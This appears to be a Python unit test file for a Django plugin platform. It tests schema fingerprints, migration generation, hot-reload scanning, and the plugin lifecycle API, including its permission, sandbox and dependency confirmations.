        row_text_length = len('9223372036854775807')
        for max_length in (24, 64, 128, 256):
            with self.subTest(max_length=max_length):
                field = plugin_database._field_from_definition(
                    'k', {'type': 'str', 'max_length': max_length, 'unique': True},
                )
                prefix = plugin_database._placeholder_prefix(model_class, field)
                self.assertTrue(prefix, '前缀不得为空')
                self.assertLessEqual(
                    len(prefix) + row_text_length,
                    max_length,
                    '前缀 + 序号不得超过列宽',
                )

    def test_api_v2_schema_fingerprint_ignores_declaration_order(self):
        """同一模型集合仅顺序不同时不得被判定为 schema 变化。"""
        from src.apps.plugin.core import database as plugin_database

        definitions = plugin_database.normalize_database_models([
            {'name': 'FingerprintAlpha', 'fields': {'id': {'type': 'uuid', 'primary_key': True}}},
            {'name': 'FingerprintBeta', 'fields': {'id': {'type': 'uuid', 'primary_key': True}}},
        ])
        reordered = list(reversed(definitions))

        self.assertEqual(
            plugin_database._api_v2_schema_fingerprint(definitions),
            plugin_database._api_v2_schema_fingerprint(reordered),
        )

    def test_api_v2_schema_fingerprint_detects_field_change(self):
        """字段内容变化必须改变指纹，顺序无关不得掩盖真实漂移。"""
        from src.apps.plugin.core import database as plugin_database

        definitions = plugin_database.normalize_database_models([
            {'name': 'FingerprintGamma', 'fields': {'id': {'type': 'uuid', 'primary_key': True}}},
        ])
        changed = plugin_database.normalize_database_models([
            {
                'name': 'FingerprintGamma',
                'fields': {
                    'id': {'type': 'uuid', 'primary_key': True},
                    'note': {'type': 'str', 'max_length': 32, 'default': ''},
                },
            },
        ])

        self.assertNotEqual(
            plugin_database._api_v2_schema_fingerprint(definitions),
            plugin_database._api_v2_schema_fingerprint(changed),
        )

    def test_api_v2_schema_fingerprint_ignores_index_order(self):
        """索引/约束列表的元素顺序不代表 schema 差异。"""
        from src.apps.plugin.core import database as plugin_database

        def build(indexes, constraints):
            """按给定索引与约束列表构造单模型声明。"""
            return plugin_database.normalize_database_models([{
                'name': 'FingerprintDelta',
                'fields': {'id': {'type': 'uuid', 'primary_key': True},
                           'a': {'type': 'int', 'default': 0},
                           'b': {'type': 'int', 'default': 0}},
                'indexes': indexes,
                'constraints': constraints,
            }])

        first = build(
            [{'fields': ['a'], 'name': 'idx_a'}, {'fields': ['b'], 'name': 'idx_b'}],
            [],
        )
        second = build(
            [{'fields': ['b'], 'name': 'idx_b'}, {'fields': ['a'], 'name': 'idx_a'}],
            [],
        )

        self.assertEqual(
            plugin_database._api_v2_schema_fingerprint(first),
            plugin_database._api_v2_schema_fingerprint(second),
        )

    def test_api_v2_schema_fingerprint_distinguishes_default_value_types(self):
        """默认值 1 与 "1" 语义不同，不能折叠成同一指纹。"""
        from src.apps.plugin.core import database as plugin_database

        as_int = plugin_database.normalize_database_models([{
            'name': 'FingerprintEpsilon',
            'fields': {'flag': {'type': 'int', 'default': 1}},
        }])
        as_str = plugin_database.normalize_database_models([{
            'name': 'FingerprintEpsilon',
            'fields': {'flag': {'type': 'str', 'max_length': 16, 'default': '1'}},
        }])

        self.assertNotEqual(
            plugin_database._api_v2_schema_fingerprint(as_int),
            plugin_database._api_v2_schema_fingerprint(as_str),
        )

    def test_generate_plugin_model_migration_creates_incremental_files(self):
        """模型变更应生成递增序号的迁移文件，声明未变时不生成。"""
        from src.apps.plugin.core.migrations import generate_plugin_model_migration

        plugin_dir = tempfile.mkdtemp()
        try:
            first = generate_plugin_model_migration(
                "sample-plugin",
                plugin_dir,
                [
                    {
                        "name": "SampleRow",
                        "table": "sample_rows",
                        "fields": {"title": {"type": "str", "max_length": 100}},
                    },
                ],
            )
            self.assertTrue(first.endswith(".py"))
            self.assertTrue(os.path.exists(first))

            unchanged = generate_plugin_model_migration(
                "sample-plugin",
                plugin_dir,
                [
                    {
                        "name": "SampleRow",
                        "table": "sample_rows",
                        "fields": {"title": {"type": "str", "max_length": 100}},
                    },
                ],
            )
            self.assertEqual(unchanged, "")

            second = generate_plugin_model_migration(
                "sample-plugin",
                plugin_dir,
                [
                    {
                        "name": "SampleRow",
                        "table": "sample_rows",
                        "fields": {
                            "title": {"type": "str", "max_length": 100},
                            "status": {"type": "str", "max_length": 20},
                        },
                    },
                ],
            )
            self.assertTrue(os.path.basename(second).startswith("0002_"))
            with open(second, encoding="utf-8") as handle:
                content = handle.read()
            self.assertIn("add_field", content)
            self.assertIn("status", content)
        finally:
            import shutil

            shutil.rmtree(plugin_dir, ignore_errors=True)

    def test_build_model_migration_operations_reports_renames_not_delete(self):
        """改名必须生成 rename 操作，不得记录成删除后新建。"""
        from src.apps.plugin.core.migrations import build_model_migration_operations

        previous = [{
            'name': 'OldRow',
            'table': 'old_rows',
            'fields': {'title': {'type': 'str', 'max_length': 100}},
            'foreign_keys': {},
            'indexes': [],
            'constraints': [],
            'unique_together': [],
        }]
        current = [{
            'name': 'NewRow',
            'table': 'new_rows',
            'renamed_from': {'name': 'OldRow', 'table': 'old_rows'},
            'fields': {
                'title': {'type': 'str', 'max_length': 100},
                'commit_sha': {'type': 'str', 'max_length': 64, 'renamed_from': 'sha'},
            },
            'foreign_keys': {},
            'indexes': [],
            'constraints': [],
            'unique_together': [],
        }]

        operations = build_model_migration_operations(previous, current)

        self.assertIn(
            {'operation': 'rename_model', 'model': 'NewRow', 'from': 'OldRow'},
            operations,
        )
        self.assertNotIn({'operation': 'delete_model', 'model': 'OldRow'}, operations)
        self.assertNotIn({'operation': 'create_model', 'model': 'NewRow'}, operations)

        field_previous = [{
            'name': 'Row',
            'table': 'rows',
            'fields': {'sha': {'type': 'str', 'max_length': 64}},
            'foreign_keys': {},
            'indexes': [],
            'constraints': [],
            'unique_together': [],
        }]
        field_current = [{
            'name': 'Row',
            'table': 'rows',
            'fields': {
                'commit_sha': {'type': 'str', 'max_length': 64, 'renamed_from': 'sha'},
            },
            'foreign_keys': {},
            'indexes': [],
            'constraints': [],
            'unique_together': [],
        }]

        field_operations = build_model_migration_operations(field_previous, field_current)

        self.assertIn(
            {'operation': 'rename_field', 'model': 'Row', 'field': 'commit_sha', 'from': 'sha'},
            field_operations,
        )
        self.assertNotIn({'operation': 'add_field', 'model': 'Row', 'field': 'commit_sha'}, field_operations)
        self.assertNotIn({'operation': 'remove_field', 'model': 'Row', 'field': 'sha'}, field_operations)

    def test_rename_is_one_shot_and_later_field_changes_still_recorded(self):
        """改名只记录一次；改名完成后该模型的字段变更必须继续被记录。

        只按 next state 判断 ``renamed_from`` 会让每轮生成都重复产出
        ``rename_model``（迁移永不收敛），并把该模型永久排除在字段 diff 之外。
        """
        from src.apps.plugin.core.migrations import build_model_migration_operations

        def model(name: str, *, renamed: bool = False, extra: bool = False) -> dict:
            """构造单个模型状态字典（测试辅助）。"""
            fields = {'title': {'type': 'str', 'max_length': 100}}
            if extra:
                fields['note'] = {'type': 'str', 'max_length': 200}
            item = {
                'name': name,
                'table': name.lower(),
                'fields': fields,
                'foreign_keys': {},
                'indexes': [],
                'constraints': [],
                'unique_together': [],
            }
            if renamed:
                item['renamed_from'] = {'name': 'OldRow', 'table': 'oldrow'}
            return item

        previous = [model('OldRow')]
        renamed = [model('NewRow', renamed=True)]

        first = build_model_migration_operations(previous, renamed)
        self.assertIn({'operation': 'rename_model', 'model': 'NewRow', 'from': 'OldRow'}, first)

        # 同一份声明再生成一次不得重复产出 rename。
        second = build_model_migration_operations(renamed, renamed)
        self.assertEqual(second, [])

        # 改名完成之后的加列必须照常记录。
        grown = [model('NewRow', renamed=True, extra=True)]
        third = build_model_migration_operations(renamed, grown)
        self.assertIn({'operation': 'add_field', 'model': 'NewRow', 'field': 'note'}, third)
        self.assertNotIn(
            {'operation': 'rename_model', 'model': 'NewRow', 'from': 'OldRow'},
            third,
        )


class PluginHotReloadMonitorTests(BaseTestCase):
    """插件热重载监控的扫描范围与触发行为测试。"""

    def test_test_artifacts_do_not_reload_but_runtime_sources_do(self) -> None:
        """测试产物不触发热重载，运行源码与 manifest 变化才触发。"""
        from pathlib import Path
        from src.apps.plugin.core.hot_reload import PluginHotReloadMonitor

        manager = MagicMock()
        manager.reconcile_runtime_state.return_value = {"loaded": [], "unloaded": []}
        monitor = PluginHotReloadMonitor(manager)
        with tempfile.TemporaryDirectory() as plugin_dir:
            root = Path(plugin_dir)
            (root / "plugin.py").write_text("value = 1\n")
            tests = root / "tests" / "browser_fixtures"
            tests.mkdir(parents=True)
            monitor._enabled_plugin_rows = MagicMock(return_value=[("p1", plugin_dir)])
            monitor._can_reload = MagicMock(return_value=True)
            self.assertEqual(monitor.scan_once(), [])
            (tests / "scenario.local.py").write_text("value = 12345\n")
            (tests / "result.json").write_text('{"passed": true}')
            self.assertEqual(monitor.scan_once(), [])
            manager.reload_plugin.assert_not_called()
            (root / "plugin.py").write_text("value = 123456\n")
            self.assertEqual(monitor.scan_once(), ["p1"])
            manager.reload_plugin.assert_called_once_with("p1", confirm_sandbox_disable=True, operation="hot_reload")
            (root / "frontend").mkdir()
            (root / "frontend" / "Page.vue").write_text("<template>content</template>")
            self.assertEqual(monitor.scan_once(), [])
            self.assertEqual(manager.reload_plugin.call_count, 1)
            (root / "plugin.yaml").write_text("id: p1\n")
            self.assertEqual(monitor.scan_once(), ["p1"])
            self.assertEqual(manager.reload_plugin.call_count, 2)

    def test_scan_once_reconciles_database_lifecycle_state(self) -> None:
        """轮询时必须先对账数据库期望状态，供其他宿主进程恢复运行时。"""
        from src.apps.plugin.core.hot_reload import PluginHotReloadMonitor

        manager = MagicMock()
        manager.reconcile_runtime_state.return_value = {
            "loaded": ["provider-core"],
            "unloaded": [],
        }
        monitor = PluginHotReloadMonitor(manager)
        monitor._enabled_plugin_rows = MagicMock(return_value=[])

        self.assertEqual(monitor.scan_once(), [])

        manager.reconcile_runtime_state.assert_called_once_with()

    def test_plugin_signature_ignores_runtime_package_metadata(self) -> None:
        """运行态依赖元数据变化不得触发插件源码热重载。"""
        from src.apps.plugin.core.hot_reload import PluginHotReloadMonitor

        manager = MagicMock()
        monitor = PluginHotReloadMonitor(manager)
        with tempfile.TemporaryDirectory() as plugin_dir:
            source_path = os.path.join(plugin_dir, "plugin.py")
            metadata_path = os.path.join(plugin_dir, "package_metadata.json")
            with open(source_path, "w", encoding="utf-8") as source_file:
                source_file.write("PLUGIN_ID = 'sample'\n")
            with open(metadata_path, "w", encoding="utf-8") as metadata_file:
                json.dump({"requirements_hash": "first"}, metadata_file)
            before = monitor._plugin_signature(plugin_dir)

            with open(metadata_path, "w", encoding="utf-8") as metadata_file:
                json.dump({"requirements_hash": "second", "installed_packages": []}, metadata_file)
            after = monitor._plugin_signature(plugin_dir)

        self.assertEqual(before, after)

    def test_scan_once_reloads_changed_enabled_plugin(self):
        """启用插件的源码签名变化后，单次扫描应触发一次重载。"""
        from src.apps.plugin.core.hot_reload import PluginHotReloadMonitor

        manager = MagicMock()
        monitor = PluginHotReloadMonitor(manager)
        monitor._enabled_plugin_rows = MagicMock(return_value=[("p1", "/tmp/p1")])
        monitor._plugin_signature = MagicMock(side_effect=[
            (1.0, 10, 1),
            (2.0, 11, 1),
        ])

        self.assertEqual(monitor.scan_once(), [])
        self.assertEqual(monitor.scan_once(), ["p1"])
        manager.reload_plugin.assert_called_once_with("p1", confirm_sandbox_disable=True, operation="hot_reload")

    def test_django_autoreload_disables_monitor_start(self):
        """Django runserver 自动重载生效时监控器不得启动自身线程。"""
        from src.apps.plugin.core.hot_reload import PluginHotReloadMonitor

        manager = MagicMock()
        monitor = PluginHotReloadMonitor(manager)
        with patch.dict(os.environ, {"RUN_MAIN": "true"}):
            self.assertFalse(monitor.start())


class PluginLifecycleTests(BaseTestCase):
    """插件生命周期 API 测试：列表、详情、启用、禁用、重载与卸载。"""

    def setUp(self):
        """准备一个禁用状态的测试插件供生命周期用例使用。"""
        super().setUp()
        self.plugin = self.create_plugin(
            name='test-plugin',
            version='1.0.0',
            description='测试插件',
            status='disabled',
        )

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.get_all_plugin_info')
    def test_list_plugins(self, mock_get_all):
        """插件列表接口应返回摘要列表且不触发刷新。"""
        mock_get_all.return_value = [{
            'id': 'test-plugin',
            'name': 'Test Plugin',
            'version': '1.0.0',
            'description': 'Test',
        }]
        self.auth_client()
        resp = self.client.get('/api/plugins/')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.assertIsInstance(data['data'], list)
        mock_get_all.assert_called_once_with(refresh=False, summary=True)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.get_all_plugin_info')
    def test_list_plugins_refreshes_records_when_requested(self, mock_get_all):
        """带 refresh=1 时列表接口应刷新插件记录。"""
        mock_get_all.return_value = [{
            'id': 'test-plugin',
            'name': 'Test Plugin',
            'version': '1.0.0',
            'description': 'Test',
        }]
        self.auth_client()

        resp = self.client.get('/api/plugins/?refresh=1')

        self.assertEqual(resp.status_code, 200)
        mock_get_all.assert_called_once_with(refresh=True, summary=True)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.get_all_plugin_info')
    def test_list_plugins_returns_summary_not_detail_manifest_fields(self, mock_get_all):
        """列表接口只返回摘要字段，不得泄漏 settings/hooks 等详情 manifest 字段。"""
        mock_get_all.return_value = [{
            'id': 'test-plugin',
            'name': 'Test Plugin',
            'version': '1.0.0',
            'description': 'Test',
            'config_entry': {'entry': 'Config.vue', 'entry_file': 'Config.vue'},
            'settings': [{'key': 'secret'}],
            'plugin_apis': [{'name': 'test.api'}],
            'plugin_hooks': [{'name': 'test.hook'}],
            'permission_requirements': [{'permission': 'plugin.secret'}],
            'permission_items': [{'code': 'plugin.secret'}],
            'audit_actions': [{'action': 'plugin.secret'}],
        }]
        self.auth_client()

        resp = self.client.get('/api/plugins/')

        self.assertEqual(resp.status_code, 200)
        plugin = resp.json()['data'][0]
        self.assertEqual(plugin['config_entry']['entry'], 'Config.vue')
        self.assertNotIn('settings', plugin)
        self.assertNotIn('plugin_apis', plugin)
        self.assertNotIn('plugin_hooks', plugin)
        self.assertNotIn('permission_requirements', plugin)
        self.assertNotIn('permission_items', plugin)
        self.assertNotIn('audit_actions', plugin)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.get_plugin_detail_info')
    def test_get_plugin_detail(self, mock_get_detail):
        """插件详情接口应返回单个插件的完整信息。"""
        mock_get_detail.return_value = {
            'id': 'test-plugin',
            'name': 'Test Plugin',
            'version': '1.0.0',
            'description': 'Test',
        }
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.read_plugin_logs')
    def test_get_plugin_logs(self, mock_read_logs):
        """插件日志接口应返回日志条目并把 limit 透传给读取函数。"""
        mock_read_logs.return_value = [{
            'timestamp': '2026-06-01 12:00:00.000',
            'level': 'ERROR',
            'source': 'apps.plugin.core.manager:load_plugin:404',
            'message': '加载插件 test-plugin 失败',
        }]
        self.auth_client()

        resp = self.client.get(f'/api/plugins/{self.plugin.name}/logs?limit=25')

        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp.json()['data'][0]['level'], 'ERROR')
        mock_read_logs.assert_called_once_with(self.plugin.name, limit=25)

    @patch('src.apps.plugin.api.plugin_api.read_plugin_logs')
    def test_get_plugin_logs_requires_manage_plugins_permission(self, mock_read_logs):
        """普通用户读取插件日志应被 403 拒绝。"""
        self.auth_client(self.regular_token)

        resp = self.client.get(f'/api/plugins/{self.plugin.name}/logs')

        self.assertEqual(resp.status_code, 403)
        self.assertEqual(resp.json()['code'], 'PERMISSION_DENIED')
        mock_read_logs.assert_not_called()

    @patch('src.apps.plugin.api.plugin_api.read_plugin_logs')
    def test_get_plugin_logs_requires_authentication(self, mock_read_logs):
        """未认证请求读取插件日志应返回 401。"""
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/logs')

        self.assertEqual(resp.status_code, 401)
        self.assertEqual(resp.json()['code'], 'TOKEN_MISSING')
        mock_read_logs.assert_not_called()

    @patch('src.apps.plugin.api.plugin_api.read_plugin_logs')
    def test_get_plugin_logs_returns_not_found_for_unknown_plugin(self, mock_read_logs):
        """不存在的插件读取日志应返回 404 且不触发读取。"""
        self.auth_client()

        resp = self.client.get('/api/plugins/missing-plugin/logs')

        self.assertEqual(resp.status_code, 404)
        mock_read_logs.assert_not_called()

    def test_get_plugin_logs_rejects_unknown_query_params(self):
        """日志接口遇到未知查询参数应返回 400。"""
        self.auth_client()

        resp = self.client.get(f'/api/plugins/{self.plugin.name}/logs?offset=1')

        self.assertEqual(resp.status_code, 400)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.refresh_plugin_records')
    def test_get_disabled_plugin_detail_from_database(self, mock_refresh):
        """禁用插件的详情应从数据库读取并给出依赖阻塞信息。"""
        self.plugin.manifest = {
            'id': self.plugin.name,
            'name': '测试插件',
            'version': '1.0.0',
            'settings': [{'key': 'enabled'}],
            'dependencies': [{'id': 'base-plugin'}],
        }
        self.plugin.permissions = ['setting.define']
        self.plugin.save(update_fields=['manifest', 'permissions'])

        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}')

        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.assertEqual(data['data']['id'], self.plugin.name)
        self.assertEqual(data['data']['status'], 'disabled')
        self.assertEqual(data['data']['settings'], [{'key': 'enabled'}])
        self.assertEqual(data['data']['dependencies'], [{'id': 'base-plugin'}])
        self.assertFalse(data['data']['lifecycle']['can_enable'])
        self.assertEqual(data['data']['lifecycle']['dependencies'][0]['id'], 'base-plugin')
        self.assertTrue(data['data']['lifecycle']['dependencies'][0]['blocking'])

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.enable_plugin')
    def test_enable_plugin(self, mock_enable):
        """启用插件接口应成功调用启用流程。"""
        mock_enable.return_value = None
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/enable', {}, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.enable_plugin')
    def test_enable_plugin_sandbox_confirmation_returns_stable_code(self, mock_enable):
        """沙箱未确认时启用接口应返回稳定的沙箱确认错误码。"""
        from src.apps.plugin.core.manager import SandboxNotConfirmedError

        mock_enable.side_effect = SandboxNotConfirmedError(self.plugin.name)

        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/enable', {}, format='json')

        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 0)
        self.assertEqual(data['code'], 'PLUGIN_SANDBOX_CONFIRMATION_REQUIRED')
        self.assertEqual(data['data']['plugin_id'], self.plugin.name)
        self.assertTrue(data['data']['sandbox_disabled'])

    @patch('src.apps.core.validation.network_rules.resolve_outbound_url', side_effect=lambda url, **kwargs: url)
    @patch('src.apps.plugin.api.plugin_api.plugin_manager.upgrade_from_git')
    def test_upgrade_git_plugin_sandbox_confirmation_returns_stable_code(self, mock_upgrade, _mock_resolve_outbound):
        """升级走后台任务：提交后轮询任务结论，sandbox 确认码保持稳定。"""
        import time

        self.plugin.install_source = {'type': 'git', 'url': 'https://example.com/test-plugin.git'}
        self.plugin.save(update_fields=['install_source'])
        mock_upgrade.return_value = {
            'status': 'sandbox_not_confirmed',
            'manifest': {
                'id': self.plugin.name,
                'name': '测试插件',
                'version': '2.0.0',
            },
        }

        self.auth_client()
        submitted = self.client.post(f'/api/plugins/{self.plugin.name}/git/upgrade', {}, format='json')

        self.assertEqual(submitted.status_code, 202)
        task_id = submitted.json()['data']['task_id']
        data = None
        deadline = time.monotonic() + 5
        while time.monotonic() < deadline:
            resp = self.client.get(f'/api/plugins/git-tasks/{task_id}')
            data = resp.json()
            if data.get('code'):
                break
            time.sleep(0.05)

        self.assertEqual(data['status'], 0)
        self.assertEqual(data['code'], 'PLUGIN_SANDBOX_CONFIRMATION_REQUIRED')
        self.assertEqual(data['data']['plugin_id'], self.plugin.name)
        self.assertTrue(data['data']['sandbox_disabled'])
        self.assertEqual(data['data']['status'], 'succeeded')
        mock_upgrade.assert_called_once_with(
            self.plugin.name,
            confirm_sandbox_disable=False,
            approved_permissions=None,
        )

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.start_git_task')
    def test_git_update_check_is_post_only(self, mock_start):
        """更新检查会触发后台 clone：POST 受理任务，GET 不再产生副作用。"""
        self.plugin.install_source = {'type': 'git', 'url': 'https://example.com/test-plugin.git'}
        self.plugin.save(update_fields=['install_source'])
        mock_start.return_value = {'task_id': '00000000-0000-0000-0000-000000000001', 'status': 'running', 'kind': 'check_update'}

        self.auth_client()
        submitted = self.client.post(f'/api/plugins/{self.plugin.name}/git/update-check')

        self.assertEqual(submitted.status_code, 202)
        self.assertEqual(submitted.json()['data']['kind'], 'check_update')
        mock_start.assert_called_once()

        rejected = self.client.get(f'/api/plugins/{self.plugin.name}/git/update-check')
        self.assertEqual(rejected.status_code, 405)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.enable_plugin')
    def test_enable_plugin_dependency_error_returns_specific_details(self, mock_enable):
        """依赖缺失时启用接口应返回 409 与具体缺失依赖列表。"""
        from src.apps.plugin.core.manager import PluginDependencyError

        mock_enable.side_effect = PluginDependencyError('oauth2-microsoft', ['oauth-provider'])

        self.auth_client()
        resp = self.client.post('/api/plugins/oauth2-microsoft/enable', {}, format='json')

        self.assertEqual(resp.status_code, 409)
        data = resp.json()
        self.assertEqual(data['status'], 0)
        self.assertEqual(data['code'], 'PLUGIN_DEPENDENCY_MISSING')
        self.assertEqual(data['data']['plugin_id'], 'oauth2-microsoft')
        self.assertEqual(data['data']['missing_or_disabled_dependencies'], ['oauth-provider'])
        self.assertIn('oauth-provider', self._get_message_text(data))
        self.assertEqual(data['message']['key'], 'api.plugin.dependencyMissing')
        self.assertEqual(data['message']['params']['dependencies'], 'oauth-provider')

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.enable_plugin')
    def test_enable_plugin_dependency_confirmation_returns_enable_plan(self, mock_enable):
        """需要连带启用依赖时启用接口应返回依赖启用计划供确认。"""
        from src.apps.plugin.core.manager import PluginDependencyEnableConfirmationRequiredError

        mock_enable.side_effect = PluginDependencyEnableConfirmationRequiredError(
            'agent-core',
            [{
                'id': 'network-helper',
                'name': 'Network Helper',
                'version': '>=1.0.0',
                'installed': True,
                'enabled': False,
                'installed_version': '1.0.0',
                'version_satisfied': True,
                'requires_enable': True,
                'auto_enable_available': True,
                'blocking': True,
                'hard_blocking': False,
            }],
        )

        self.auth_client()
        resp = self.client.post('/api/plugins/agent-core/enable', {}, format='json')

        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 0)
        self.assertEqual(data['code'], 'PLUGIN_DEPENDENCY_ENABLE_CONFIRMATION_REQUIRED')
        self.assertEqual(data['data']['plugin_id'], 'agent-core')
        self.assertEqual(data['data']['dependencies'][0]['id'], 'network-helper')
        self.assertTrue(data['data']['dependencies'][0]['auto_enable_available'])

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.enable_plugin')
    def test_enable_plugin_forwards_dependency_enable_confirmation(self, mock_enable):
        """enable_dependencies 确认参数应透传给启用流程。"""
        mock_enable.return_value = None

        self.auth_client()
        resp = self.client.post('/api/plugins/agent-core/enable', {
            'enable_dependencies': True,
        }, format='json')

        self.assertEqual(resp.status_code, 200)
        mock_enable.assert_called_once_with(
            'agent-core',
            confirm_sandbox_disable=False,
            enable_dependencies=True,
        )

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.enable_plugin')
    def test_enable_plugin_agreement_required_returns_specific_details(self, mock_enable):
        """需要接受协议时启用接口应返回协议明细与使用指引。"""
        from src.apps.plugin.core.manager import PluginAgreementRequiredError

        mock_enable.side_effect = PluginAgreementRequiredError('contract-plugin', [{
            'id': 'privacy',
            'type': 'privacy',
            'title': {'zh-CN': '隐私说明'},
            'summary': {'zh-CN': '第三方服务访问'},
            'content': {'zh-CN': '会访问第三方服务'},
            'version': '2',
            'required': True,
        }], usage_guide={'zh-CN': '先配置令牌'})

        self.auth_client()
        resp = self.client.post('/api/plugins/contract-plugin/enable', {}, format='json')

        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 0)
        self.assertEqual(data['code'], 'PLUGIN_AGREEMENT_REQUIRED')
        self.assertEqual(data['data']['plugin_id'], 'contract-plugin')
        self.assertEqual(data['data']['agreements'][0]['id'], 'privacy')
        self.assertEqual(data['data']['agreements'][0]['type'], 'privacy')
        self.assertEqual(data['data']['usage_guide']['zh-CN'], '先配置令牌')
        self.assertEqual(data['message']['key'], 'api.plugin.agreementsNeedAcceptanceBeforeEnable')

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.enable_plugin')
    def test_enable_plugin_permission_response_includes_dependency_approval_groups(self, mock_enable):
        """权限未审批时启用响应应按插件分组返回待审批权限。"""
        from src.apps.plugin.core.manager import PermissionNotApprovedError

        approvals = [{
            'plugin_id': 'network-helper',
            'plugin_name': 'Network Helper',
            'approved_permissions': [],
            'unapproved_permissions': ['network.access'],
            'permission_details': perm_decls('network.access'),
        }, {
            'plugin_id': 'agent-core',
            'plugin_name': 'Agent Core',
            'approved_permissions': [],
            'unapproved_permissions': ['command.execute'],
            'permission_details': perm_decls('command.execute'),
        }]
        mock_enable.side_effect = PermissionNotApprovedError(
            'agent-core',
            ['network.access', 'command.execute'],
            permission_details=[
                *approvals[0]['permission_details'],
                *approvals[1]['permission_details'],
            ],
            permission_approvals=approvals,
        )

        self.auth_client()
        resp = self.client.post('/api/plugins/agent-core/enable', {
            'enable_dependencies': True,
        }, format='json')

        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['code'], 'PLUGIN_PERMISSION_APPROVAL_REQUIRED')
        self.assertEqual(
            [item['plugin_id'] for item in data['data']['permission_approvals']],
            ['network-helper', 'agent-core'],
        )

    def test_accept_agreements_records_declared_versions(self):
        """接受协议应记录 manifest 中声明的协议版本号。"""
        self.plugin.manifest = {
            'id': self.plugin.name,
            'name': '测试插件',
            'version': '1.0.0',
            'agreements': [{
                'id': 'terms',
                'title': {'zh-CN': '服务条款'},
                'content': {'zh-CN': '请先同意'},
                'version': '3',
            }],
        }
        self.plugin.save(update_fields=['manifest'])

        self.auth_client()
        resp = self.client.post(
            f'/api/plugins/{self.plugin.name}/agreements/accept',
            {'agreement_ids': ['terms']},
            format='json',
        )

        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.plugin.refresh_from_db()
        self.assertEqual(self.plugin.accepted_agreements, {'terms': '3'})

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.disable_plugin')
    def test_disable_plugin(self, mock_disable):
        """禁用插件接口应成功调用禁用流程。"""
        mock_disable.return_value = None
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/disable')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.reload_plugin')
    def test_reload_plugin(self, mock_reload):
        """重载插件接口应成功调用重载流程。"""
        mock_reload.return_value = None
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/reload', {}, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.reload_plugin')
    def test_reload_permission_denial_does_not_dispatch(self, mock_reload: MagicMock) -> None:
        """普通、无角色与匿名请求不得触发插件重载或改变状态。"""
        from src.util.jwtUtils import generate_access_token

        denied_user = self.create_user('reload-denied')
        denied_token = generate_access_token(denied_user.id, denied_user.userName)
        for token in (self.regular_token, denied_token):
            self.auth_client(token)
            response = self.client.post(f'/api/plugins/{self.plugin.name}/reload', {}, format='json')
            self.assertEqual(response.status_code, 403)
            self.assertEqual(response.json()['status'], 0)
        self.client.credentials()
        response = self.client.post(f'/api/plugins/{self.plugin.name}/reload', {}, format='json')
        self.assertIn(response.status_code, (401, 403))
        mock_reload.assert_not_called()
        self.plugin.refresh_from_db()
        self.assertEqual(self.plugin.status, 'disabled')

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.unload_plugin')
    def test_unload_plugin(self, mock_unload):
        """卸载插件接口应成功调用卸载流程。"""
        mock_unload.return_value = None
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/unload')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.delete_plugin')
    def test_delete_plugin(self, mock_delete):
        """带确认与清理选项的删除接口应把选项透传给删除流程。"""
        mock_delete.return_value = {'total_nodes': 0}
        self.auth_client()
        resp = self.client.post(
            f'/api/plugins/{self.plugin.name}/delete',
            {
                'confirm': True,
                'plugin_id': self.plugin.name,
                'cleanup_options': {
                    'registered_data': True,
                    'object_storage': False,
                    'local_data': True,
                },
            },
            format='json',
        )
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        mock_delete.assert_called_once_with(
            self.plugin.name,
            cleanup_options={
                'local_data': True,
                'object_storage': False,
                'registered_data': True,
            },
        )

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.delete_plugin')
    def test_delete_plugin_requires_confirmation(self, mock_delete):
        """缺少确认的删除请求应返回 409 且不执行删除。"""
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/delete', {}, format='json')
        self.assertEqual(resp.status_code, 409)
        data = resp.json()
        self.assertEqual(data['status'], 0)
        self.assertTrue(data['data']['confirm_required'])
        mock_delete.assert_not_called()

